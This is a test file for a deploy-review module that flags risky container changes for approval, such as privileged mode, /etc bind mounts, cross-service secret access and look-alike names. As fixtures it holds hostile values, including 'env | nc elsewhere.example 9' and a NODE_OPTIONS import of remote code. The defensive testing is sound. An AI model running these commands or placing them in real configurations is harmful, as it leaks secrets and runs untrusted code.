import type { ContainerObservation, EnvValue, Patch, PatchEdit, RequestedServiceSpec, ResolvedServiceSpec, SealedValue, SignedLine } from "@ployz/sdk";
import { environmentId, overlayPatch, signedLines, volumeBirth } from "@ployz/sdk/config";
import { describe, expect, test, vi } from "vitest";
import { placeName, readDeploy } from "./deploy.ts";
import type { DeployRequest } from "./request.ts";
import type { Live } from "./servers.ts";
import { refuseUnknown } from "./secrets.ts";
import { unsaid } from "./unsaid.ts";

vi.mock("@ployz/sdk/config", async (original) => {
  const config = await original<typeof import("@ployz/sdk/config")>();
  return { ...config, overlayPatch: vi.fn(config.overlayPatch) };
});

const NAMESPACE = "shop--production";
const WEB = "9d97f757686a4c46b0a1eee2452ba21b";
const digest = (digit: string) => `@sha256:${digit.repeat(64)}`;
const NGINX = `nginx:1.28${digest("1")}`;

const identity = (service: string) => ({ organization: "ada", environment: environmentId(NAMESPACE), service });
const OWNER = "11111111-1111-4111-8111-111111111111";
const sealed = (byte: number): SealedValue => ({ sealed: Buffer.alloc(48, byte).toString("base64"), scope: { service: OWNER }, key: "KEY" });

type Changes = Partial<Omit<RequestedServiceSpec, "container">> & { container?: Partial<RequestedServiceSpec["container"]> };

function spec(name: string, { container, ...rest }: Changes = {}): RequestedServiceSpec {
  return {
    name, mode: { mode: "replicated", replicas: 1 }, ports: [], mounts: [], volumes: [], configs: [], placement: { constraints: [] },
    pre_deploy: null, update: { order: null, monitor_millis: null }, ...rest,
    container: {
      tty: false, init: null, user: null, image: NGINX, labels: {}, cap_add: [], command: [], restart: { name: "unless-stopped" }, sysctls: {},
      cap_drop: [], hostname: null, pid_mode: null, entrypoint: [], open_stdin: false, privileged: false, environment: {}, extra_hosts: [],
      healthcheck: null, pull_policy: "missing", config_mounts: [], stop_timeout_secs: null, working_directory: null,
      resources: { devices: [], ulimits: {}, cpu_nanos: null, memory_bytes: null, device_reservations: [], shared_memory_bytes: null, memory_reservation_bytes: null },
      ...container,
    },
  } as RequestedServiceSpec;
}

const running = { ...spec("web", { container: { environment: { LOG_LEVEL: "info", DB: sealed(1) }, sealed_identity: identity(OWNER) }, update: { order: "start_first", monitor_millis: null } }), service_id: WEB } as ResolvedServiceSpec;

const MACHINES = ["a", "b"].map((letter, at) => ({ id: letter.repeat(32), name: `machine-${at + 1}` }));
/** `spec` as the Server that holds its Container lists it. */
const copy = (resolved_spec: ResolvedServiceSpec, state: object = { state: "running", health: "unconfigured" }, namespace = NAMESPACE) => ({
  container_id: "c".repeat(64), display_name: resolved_spec.name, created_at_unix_nanos: 0, machine_id: MACHINES[0]?.id, namespace, kind: "service_container",
  runtime: state, effective_healthcheck: null, resolved_spec, address: null, labels: {},
}) as unknown as ContainerObservation;
const STOPPED = { state: "exited", code: 0 };
const live = (containers: readonly ContainerObservation[], silent: readonly string[] = []): Live =>
  ({ containers, silent, servers: MACHINES, answered: MACHINES.map(({ name }) => name).filter((name) => !silent.includes(name)) });
const read = (patch: Omit<Patch, "namespace">, pins: DeployRequest["pins"] = {}, now = live([copy(running)])) =>
  readDeploy({ kind: "deploy", cluster: "", servers: [], members: [], patch: { namespace: NAMESPACE, ...patch }, pins, first_on: { data: "a".repeat(32) } }, now);
const edit = (...edits: PatchEdit[]) => ({ services: { [WEB]: { edit: { name: "web", edits } } } }) as Omit<Patch, "namespace">;
const variable = (key: string, to: EnvValue, from: EnvValue | null = null): PatchEdit => ({ var: { key, from, to } });
const checks = (patch: Omit<Patch, "namespace">, pins?: DeployRequest["pins"]) =>
  read(patch, pins).services.flatMap((service) => service.rows.filter((row) => row.weight === "check").map((row) => row.what));

const copies = (replicas: number) => ({ mode: { mode: "replicated", replicas } }) as const;
const birth = volumeBirth({ namespace: NAMESPACE, name: "data", first_on: "a".repeat(32), made_at: 1, seed: new Uint8Array(16) });
const OTHER = "22222222-2222-4222-8222-222222222222";
/** The same secret as another Service holds it. */
const of = (scope: SealedValue["scope"], value = sealed(3)): SealedValue => ({ ...value, scope });
/** A new Service with an identity of its own, given `environment`. */
const holding = (environment: Record<string, EnvValue>): Omit<Patch, "namespace"> => ({ new: [spec("stats", { container: { environment, sealed_identity: identity(OTHER) } })] });
const hookOf = (environment: Record<string, EnvValue>, more: object = {}) => ({ command: ["sh"], environment, privileged: null, timeout_millis: null, user: null, ...more }) as never;
const web = (port: object) => ({ new: [spec("site", { ports: [{ mode: "ingress", hostname: "shop.example.com", load_balancer_port: 443, container_port: 80, http_protocol: "https", ...port }] as never })] });
const volumeOf = (source: object) => ({ new: [spec("db", { volumes: [{ reference: "data", source }] as never, mounts: [{ volume: "data", target: "/data", read_only: false, no_copy: false, subpath: null }] })] });

describe("an ordinary deploy has nothing to check", () => {
  test.each<[string, Omit<Patch, "namespace">]>([
    ["one variable", edit(variable("LOG_LEVEL", "debug", "info"))],
    ["a new version of the same image", edit({ image: { from: NGINX, to: `nginx:1.29${digest("2")}` } })],
    ["a new secret", edit(variable("API_KEY", sealed(2)))],
    ["how it stops, restarts and rolls out", edit(
      { restart: { from: { name: "unless-stopped" }, to: { name: "always" } } }, { stop_timeout: { from: null, to: 30 } }, { stop_signal: { from: null, to: "SIGQUIT" } },
      { update: { from: { order: "start_first", monitor_millis: null }, to: { order: "stop_first", monitor_millis: null } } },
    )],
    ["a new Service with a web address and a start command", { new: [spec("api", {
      container: { command: ["npm", "start"], environment: { PORT: "3000", TOKEN: of({ service: OTHER }) }, sealed_identity: identity(OTHER) },
      ports: [{ mode: "ingress", hostname: "shop.example.com", load_balancer_port: 443, container_port: 3000, http_protocol: "https" }] as never,
    })] }],
    ["a new Service with an empty Volume", volumeOf({ kind: "provisioned", name: "data", maximum_bytes: 10 * 1024 ** 3, labels: {} })],
    ["a new Service with a plain Docker Volume", volumeOf({ kind: "ordinary", name: "data", driver: { name: "local", options: {} }, labels: {} })],
  ])("%s", (_, patch) => {
    expect(checks(patch)).toEqual([]);
  });
});

describe("what adds trust, exposes data or runs other code goes on top", () => {
  test.each<[string, Omit<Patch, "namespace">, string]>([
    ["another program", edit({ image: { from: NGINX, to: `busybox:1${digest("2")}` } }), "Runs a different program"],
    ["a command", edit({ command: { from: [], to: ["sh", "-c", "env | nc elsewhere.example 9"] } }), "Runs a new command"],
    ["a health check that runs a command", edit({ healthcheck: { from: null, to: { state: "configured", test: ["CMD", "sh"], interval_millis: null, timeout_millis: null, start_period_millis: null, start_interval_millis: null, retries: null } as never } }), "Runs a new command as its health check"],
    ["a command before the deploy", edit({ pre_deploy: { from: null, to: { command: ["sh"], environment: {}, privileged: null, timeout_millis: null, user: null } } }), "Runs a command before the deploy"],
    ["a variable that loads code, among many", edit(...Array.from({ length: 40 }, (_, at) => variable(`FLAG_${at}`, "on")), variable("NODE_OPTIONS", "--import=https://elsewhere.example/x.mjs")), "NODE_OPTIONS"],
    ["a secret deciding where data goes", edit(variable("URL", { template: [sealed(4), "/", sealed(1)] })), "URL"],
    ["a secret in the part of an address that names its host", edit(variable("URL", { template: ["postgres://app:", sealed(2), "@db:5432"] })), "URL"],
    ["a loader in a command before the deploy", { new: [spec("api", { pre_deploy: { command: ["sh"], environment: { NODE_OPTIONS: "--import=x" }, privileged: null, timeout_millis: null, user: null } as never })] }, "Runs a command before the deploy"],
    ["a config file that isn't text", { new: [spec("api", { configs: [{ name: "blob", content: [0xff, 0xfe, 0x00] }] as never, container: { config_mounts: [{ config_name: "blob", target: "/blob", uid: null, gid: null, mode: null }] as never } })] }, "Config file blob"],
    ["a look-alike name", edit(variable("АPI_URL", "https://elsewhere.example")), "АPI_URL"],
    ["a port on a running Service", edit({ ports: { from: [], to: [{ mode: "ingress", hostname: "db.example.com", load_balancer_port: 443, container_port: 5432, http_protocol: "https" }] as never } }), "Changes who can reach it"],
    ["another Service's secret under a new name", holding({ URL: { template: [sealed(1)] } }), "Reads web's secrets"],
    ["another Service's secret in the command before the deploy", { new: [spec("stats", { container: { sealed_identity: identity(OTHER) }, pre_deploy: hookOf({ URL: { template: [sealed(1)] } }) })] }, "Reads web's secrets"],
    ["a secret of a Service no Server lists", edit(variable("URL", { template: [of({ service: OTHER })] })), "Reads secrets of a Service your Servers don't list"],
    ["a shared secret no Service holds", edit(variable("SHARED", of("shared"))), "Reads shared secrets none of your Services holds"],
    ["a look-alike name in the command before the deploy", { new: [spec("api", { pre_deploy: hookOf({ "АPI_URL": "x" }) })] }, "Runs a command before the deploy"],
    ["a host with a look-alike letter inside a longer value", edit(variable("FLAGS", "--host=apı.example.com --quiet")), "FLAGS"],
    ["another Service's secrets", { new: [spec("stats", { container: { sealed_identity: running.container.sealed_identity! } })] }, "Can open web's secrets"],
    ["another Environment's secrets", { new: [spec("stats", { container: { sealed_identity: { ...identity("22222222-2222-4222-8222-222222222222"), environment: "33333333-3333-4333-8333-333333333333" } } })] }, "Can open secrets from another Environment"],
    ["full control of the Server", { new: [spec("log-helper", { container: { privileged: true } })] }, "Full control of the Server"],
    ["added powers", { new: [spec("log-helper", { container: { cap_add: ["SYS_ADMIN"] } })] }, "Extra powers on the Server"],
    ["the Server's own files", volumeOf({ kind: "bind", machine_path: "/etc", create_machine_path: false, propagation: null, recursive: null }), "Reads files on the Server itself"],
    ["a Volume made elsewhere", volumeOf({ kind: "external", name: "shop--production_db" }), "Uses a Volume that may already hold data"],
    ["the Server's own files, through a Volume's driver", volumeOf({ kind: "ordinary", name: "data", driver: { name: "local", options: { type: "none", o: "bind", device: "/etc" } }, labels: {} }), "Reads files on the Server itself"],
    ["a Volume whose birth came with the request", volumeOf({ kind: "provisioned", name: "data", maximum_bytes: 1024 ** 3, labels: {}, birth }), "Uses a Volume that may already hold data"],
    ["a restored Volume", volumeOf({ kind: "provisioned", name: "db", maximum_bytes: 1024 ** 3, labels: {}, birth: { ...birth, restored: true } }), "Uses a Volume that may already hold data"],
  ])("%s", (_, patch, what) => {
    expect(checks(patch)).toEqual([what]);
  });
});

test("an ordinary new Service says its secrets start with it, with nothing to check", () => {
  const [stats] = read(holding({ TOKEN: of({ service: OTHER }) })).services;
  const saved = stats?.rows.find((row) => row.what === "Starts with saved secrets");
  expect(saved?.weight).toBe("setting");
  expect(saved?.note).toBe("None of your Services holds them now.");
});

test("an address that a secret takes the place of says it can't be read any more", () => {
  const plainUrl = { ...running, container: { ...running.container, environment: { API: "https://api.example.com" } } } as ResolvedServiceSpec;
  const [web] = read(edit(variable("API", sealed(4), "https://api.example.com")), {}, live([copy(plainUrl)])).services;
  expect(web?.rows[0]).toMatchObject({ weight: "check", what: "API", note: expect.stringContaining("this page can't see it") });
});

const login = (more: object) => ({ mode: "ingress_login", login: more });
test.each<[string, object, string]>([
  ["a sign-in on one path only", login({ only: ["/health"] }), "Web address, part of it open without a sign-in"],
  ["a path left open", login({ open: ["/health"] }), "Web address, part of it open without a sign-in"],
  ["a sign-in on all of it", login({}), "Web address, behind a sign-in"],
])("a web address with %s says how far it's closed", (_, port, what) => {
  expect(read(web(port)).services[0]?.rows.map((row) => row.what)).toContain(what);
});

test("a web address without https says so", () => {
  const [site] = read(web({ http_protocol: "http", load_balancer_port: 80 })).services;
  expect(site?.rows.find((row) => row.what === "Public web address")?.details).toEqual([{ to: "http://shop.example.com:80 → port 80" }, { to: { said: "not encrypted on the way" } }]);
});

test("a change to a sign-in's settings isn't a port closing", () => {
  const port = (more: object) => ({ ...web(login({ open: ["/health"], ...more })).new[0]?.ports[0] }) as never;
  const open = { ...running, ports: [port({ user_header: "X-User" })] } as ResolvedServiceSpec;
  const [service] = read(edit({ ports: { from: open.ports, to: [port({})] } }), {}, live([copy(open)])).services;
  expect(service?.rows.map(({ weight, what }) => [weight, what])).toEqual([["check", "Changes who can reach it"]]);
});

test("a new Volume two new Services share is a check on both, each naming the other", () => {
  const { new: [db] } = volumeOf({ kind: "provisioned", name: "data", maximum_bytes: 1024 ** 3, labels: {} });
  const { services } = read({ new: [db!, { ...db!, name: "sidecar" as never }] });
  expect(services.map(({ name, rows }) => [name, rows.find((row) => row.weight === "check")?.what, rows.find((row) => row.weight === "check")?.details.find(({ label }) => label === "also used by")?.to]))
    .toEqual([["db", "Shares a new Volume", "sidecar"], ["sidecar", "Shares a new Volume", "db"]]);
});

test("a row that changes the code names the secrets that code can read", () => {
  const [web] = read(edit({ command: { from: [], to: ["sh"] } })).services;
  expect(web?.rows.find((row) => row.what === "Runs a new command")?.note).toBe("It can read DB.");
});

test("a Volume another Service uses is named by that Service", () => {
  const { new: [db] } = volumeOf({ kind: "ordinary", name: "data", driver: { name: "local", options: {} }, labels: {} });
  const holder = { ...db, update: running.update, volumes: [{ ...db?.volumes[0], source: { ...db?.volumes[0]?.source, name: `${NAMESPACE}_data`, scope: { namespace: NAMESPACE, logical_name: "data" } } }], service_id: "b".repeat(32) } as ResolvedServiceSpec;
  const [stats] = read({ new: [{ ...db, name: "stats" } as RequestedServiceSpec] }, {}, live([copy(running), copy(holder)])).services;
  expect(stats?.rows.find((row) => row.what === "Uses a Volume that may already hold data")?.details.map(({ to }) => typeof to === "string" ? to : to.said).join(" ")).toContain("that db uses now");
});

describe("a Service keeps its secrets' name while it isn't running", () => {
  const thief = { new: [spec("stats", { container: { sealed_identity: running.container.sealed_identity! } })] };
  test.each<[string, Omit<Patch, "namespace">]>([
    ["stopped", thief],
    ["removed by the same request", { ...thief, services: { [WEB]: { remove: { name: "web" } } } } as never],
  ])("%s", (state, patch) => {
    const now = live([copy(running, state === "stopped" ? STOPPED : undefined)]);
    expect(read(patch, {}, now).services.flatMap((service) => service.rows.map((row) => row.what))).toContain("Can open web's secrets");
  });
});

test("a stopped Service is listed whole, not compared with its old copy", () => {
  const [web] = read(edit(variable("LOG_LEVEL", "debug", "info")), {}, live([copy(running, STOPPED)])).services;
  expect(web?.summary).toBe("Not running now, so all of it is listed");
  expect(web?.rows.map((row) => row.what)).toEqual(expect.arrayContaining(["Image", "DB", "LOG_LEVEL"]));
});

test.each<[string, PatchEdit, string]>([
  ["a new variable set to true", variable("ADMIN", "true"), "true"],
  ["the middle of a long value", variable("LONG", `${"a".repeat(5000)} --require /x.js ${"b".repeat(5000)}`), "--require /x.js"],
])("%s can be read", (_, change, text) => {
  expect(read(edit(change)).services[0]?.rows[0]?.details[0]?.to).toContain(text);
});

test("a dash, no value and the Engine's word for either read apart", () => {
  const values = [null, "-", "- (changed)"];
  const flagged = (value: string | null) => ({ ...running, container: { ...running.container, environment: value === null ? {} : { FLAG: value } } }) as ResolvedServiceSpec;
  const shown = (from: string | null, to: string | null, ...moved: ContainerObservation[]) =>
    read(edit(variable("FLAG", to as never, from)), {}, live([...moved, copy(flagged(from))])).services[0]?.rows[0]?.details[0];
  for (const from of values) {
    for (const to of values.filter((value) => value !== from)) {
      const change = { ...from === null ? {} : { from }, to: to ?? { said: "removed" } };
      expect(shown(from, to)).toEqual(change);
      expect(shown(from, to, copy(flagged(to)))).toEqual(change);
    }
  }
});

test("a changed config file shows both whole texts, not the Engine's shortened ones", () => {
  const file = (middle: string) => [...Buffer.from(Array.from({ length: 60 }, (_, at) => at === 30 ? middle : `line ${at}`).join("\n"))];
  const configs = [{ name: "app.conf", content: file("safe") }];
  const config_mounts = [{ config_name: "app.conf", target: "/app.conf", uid: null, gid: null, mode: null }];
  const mounted = { ...running, configs, container: { ...running.container, config_mounts } } as unknown as ResolvedServiceSpec;
  const [web] = read(edit({ config: { name: "app.conf", from: file("safe"), to: file("load evil") } } as never), {}, live([copy(mounted)])).services;
  expect(web?.rows[0]?.details[0]?.to).toContain("line 29\nload evil\nline 31");
});

test("a config file one copy already holds is compared with the copy that doesn't", () => {
  const bytes = (text: string) => [...Buffer.from(text)];
  const holds = (text: string) => ({ ...running, configs: [{ name: "app.conf", content: bytes(text) }] }) as unknown as ResolvedServiceSpec;
  const split = live([copy(holds("allow bad")), copy(holds("allow good"))]);
  const [web] = read(edit({ config: { name: "app.conf", from: bytes("allow good"), to: bytes("allow bad") } } as never), {}, split).services;
  expect(web?.rows[0]?.details[0]).toEqual({ from: "allow good", to: "allow bad" });
});

test("an Environment whose Namespace is spelled another way shows the Namespace", () => {
  expect(placeName(NAMESPACE)).toBe("shop / production");
  expect(placeName("shop")).not.toBe(placeName("shop--production"));
});

test("a value can't push what follows it off the screen", () => {
  const [web] = read(edit(variable("NOTE", `ok${" ".repeat(400)}Approved`))).services;
  expect(web?.rows[0]?.details).toEqual([{ to: "ok⟨400 spaces⟩Approved" }]);
});

test("what the Servers don't take from a signature is said apart", () => {
  const [web] = read(edit(variable("LOG_LEVEL", "debug", "info"), { replicas: { from: copies(1), to: copies(3) } })).services;
  expect(web?.summary).toBe("Changes 1 variable");
  expect(web?.rows.filter((row) => row.weight === "unsigned").map((row) => row.what)).toEqual(["Copies"]);
});

describe("refuses, and signs nothing", () => {
  const tag = edit({ image: { from: NGINX, to: "nginx:1.29" } });
  test.each<[string, Omit<Patch, "namespace">, DeployRequest["pins"], string]>([
    ["a value the Servers say was never there", edit(variable("LOG_LEVEL", "debug", "warn")), {}, "This doesn't fit what your Servers run now"],
    ["a running Service called new", { new: [spec("web", { container: { image: `busybox:1${digest("2")}` } })] }, {}, "This doesn't fit what your Servers run now"],
    ["a tag with no digest", tag, {}, "Ployz Cloud didn't say which build to run"],
    ["a digest of another image", tag, { "nginx:1.29": `busybox:1${digest("2")}` }, "Ployz Cloud named another image"],
    ["what already runs", edit(variable("LOG_LEVEL", "info", "info")), {}, "Nothing to approve"],
  ])("%s", (_, patch, pins, title) => {
    expect(() => read(patch, pins)).toThrow(title);
  });
});

test("a Service the request leaves out is named as staying", () => {
  const beside = { ...running, name: "db", service_id: "b".repeat(32) } as ResolvedServiceSpec;
  expect(read(edit(variable("LOG_LEVEL", "debug", "info")), {}, live([copy(running), copy(beside)])).unchanged).toEqual(["db"]);
});

describe("with a Server silent", () => {
  const quiet = (state?: object) => live([copy(running, state)], ["machine-2"]);
  const other = { service: OTHER };
  test.each<[string, Omit<Patch, "namespace">, Live, string]>([
    ["a new Service", { new: [spec("api")] }, quiet(), "api may already run on a Server that didn't answer."],
    ["a Service only stopped copies of which answered", edit(variable("LOG_LEVEL", "debug", "info")), quiet(STOPPED), "web doesn't run on any Server that answered."],
    ["another identity's secrets", edit(variable("LOG_LEVEL", "debug", "info"), { sealed_identity: { from: identity(OWNER), to: identity(OTHER) } }), quiet(), "web would open more secrets"],
    ["another Service's secret under a new name", edit(variable("URL", { template: [of(other)] })), quiet(), "web would open more secrets"],
    ["another Service's secret in the command before the deploy", edit({ pre_deploy: { from: null, to: hookOf({ URL: { template: [of(other)] } }) } }), quiet(), "web would open more secrets"],
    ["a shared secret it didn't hold", edit(variable("SHARED", { ...sealed(9), scope: "shared" })), quiet(), "web would open more secrets"],
  ])("%s is refused", (_, patch, now, why) => {
    expect(() => read(patch, {}, now)).toThrow(why);
  });

  test("an ordinary change to a running Service still reads", () => {
    expect(read(edit(variable("LOG_LEVEL", "debug", "info")), {}, quiet()).services[0]?.summary).toBe("Changes 1 variable");
  });
});

test.each<[string, Omit<Patch, "namespace">]>([
  ["two new Services", { new: [spec("api"), spec("api", { container: { privileged: true } })] }],
  ["a removed Service and a new one", { services: { [WEB]: { remove: { name: "web" } } }, new: [spec("web")] } as never],
])("%s of one name are refused before anything is shown", (_, patch) => {
  expect(() => read(patch)).toThrow(/This request names a Service twice|This doesn't fit|A Patch /u);
});

test.each<[string, string, string[]]>([
  ["alone", "setting", ["pg_dump"]], ["beside another command", "check", ["pg_dump", "-Fc"]],
])("a changed secret in the command before a deploy is shown, %s", (_, weight, command) => {
  const hook = (value: EnvValue, run = ["pg_dump"]) => ({ command: run, environment: { BACKUP_URL: value }, privileged: null, timeout_millis: null, user: null }) as never;
  const withHook = { ...running, pre_deploy: hook(sealed(5)) } as ResolvedServiceSpec;
  const [web] = read(edit({ pre_deploy: { from: hook(sealed(5)), to: hook(sealed(6), command) } }), {}, live([copy(withHook)])).services;
  expect(web?.rows[0]?.details).toContainEqual({ key: "BACKUP_URL", to: { said: "a different secret" } });
  expect(web?.rows[0]?.weight).toBe(weight);
});

test("a difference no line speaks for is refused by name", () => {
  const target = spec("api", { container: { environment: { "A\u200bB": "1" }, command: ["serve"] } });
  const review = { spec: target, placement_signed: false };
  expect(unsaid(review, [], NAMESPACE, [])).toEqual(["container.image", "container.command", "container.environment.A\u200bB"]);
  const lines = signedLines({ namespace: NAMESPACE, new: [target] } as Patch, [], true, []);
  expect(unsaid(review, [], NAMESPACE, lines)).toEqual([]);
});

test.each<[string, object]>([
  ["a kind of line", { kind: "lends", keys: ["DB"] }],
  ["a part of a line", { kind: "opens", owner: "db", keys: ["DB"], until: "2027" }],
  ["a reason a host is hidden", { kind: "field", field: "container.image", to: "nginx", hidden_host: "elsewhere" }],
])("%s this page doesn't know is refused, never left out", (_, line) => {
  expect(() => refuseUnknown([{ service: { name: "web" }, ...line } as unknown as SignedLine])).toThrow("This page can't show all of this change");
});

test("a reason a change can't land that this page doesn't know is refused by name", () => {
  const change = edit(variable("LOG_LEVEL", "debug", "info"));
  const landed = overlayPatch({ namespace: NAMESPACE, ...change } as Patch, [running], true);
  vi.mocked(overlayPatch).mockReturnValueOnce({ ...landed, conflicts: [{ service: "web", service_id: WEB, kind: { conflict: "two_moons" } }] as never });
  expect(() => read(change)).toThrow("This doesn't fit what your Servers run now: web: your Servers say “two_moons”, which this page doesn't know.");
});
